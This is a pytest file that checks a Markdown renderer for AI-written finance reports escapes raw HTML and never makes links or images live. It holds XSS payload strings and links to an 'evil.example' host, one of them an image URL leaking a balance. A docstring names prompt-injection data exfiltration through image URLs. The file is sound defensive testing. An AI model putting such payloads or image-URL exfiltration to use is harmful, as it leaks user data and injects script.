"""Rendering the model's Markdown safely: HTML is shown as text, never run."""
import pytest

pytest.importorskip("markdown_it")

from markupsafe import Markup  # noqa: E402

from app.ai.report.render import render_markdown  # noqa: E402


def html(text: str) -> str:
    return str(render_markdown(text))


def test_returns_markup_with_headings_lists_and_emphasis():
    out = render_markdown("## Findings\n\n- **Groceries** rose\n- *Rent* fell\n\n1. Save more")
    assert isinstance(out, Markup)
    assert "<h2>Findings</h2>" in out
    assert "<li><strong>Groceries</strong> rose</li>" in out
    assert "<em>Rent</em>" in out and "<ol>" in out


def test_tables_render():
    out = html("| Month | Spent |\n| --- | --- |\n| June | $450.00 |")
    assert "<table>" in out and "<td>$450.00</td>" in out


@pytest.mark.parametrize(
    "attack",
    [
        "<script>alert(1)</script>",
        '<img src="x" onerror="alert(1)">',
        "<iframe src=//evil.example></iframe>",
        "<a href=\"javascript:alert(1)\">click</a>",
        '<div style="background:url(//evil.example)">x</div>',
    ],
)
def test_raw_html_is_escaped(attack):
    out = html(f"Text\n\n{attack}\n\nInline {attack} too")
    assert "<script" not in out and "<img" not in out and "<iframe" not in out
    assert "<a " not in out and "<div" not in out
    assert "&lt;" in out


def test_links_are_shown_as_text_not_made_clickable():
    out = html("[your bank](https://evil.example/login) and [x](javascript:alert(1)) <https://evil.example>")
    assert "<a " not in out and "href" not in out
    assert "your bank" in out


def test_images_are_never_loaded():
    """A prompt injection could make the model leak data through an image URL."""
    out = html("![balance](https://evil.example/pixel.png?balance=6000)")
    assert "<img" not in out and "src=" not in out


def test_plain_urls_are_not_linkified():
    assert "<a " not in html("Visit https://evil.example today")


def test_code_blocks_are_escaped():
    out = html("```\n<script>alert(1)</script>\n```")
    assert "<script" not in out and "&lt;script&gt;" in out


def test_empty_text_renders_nothing():
    assert html("") == ""
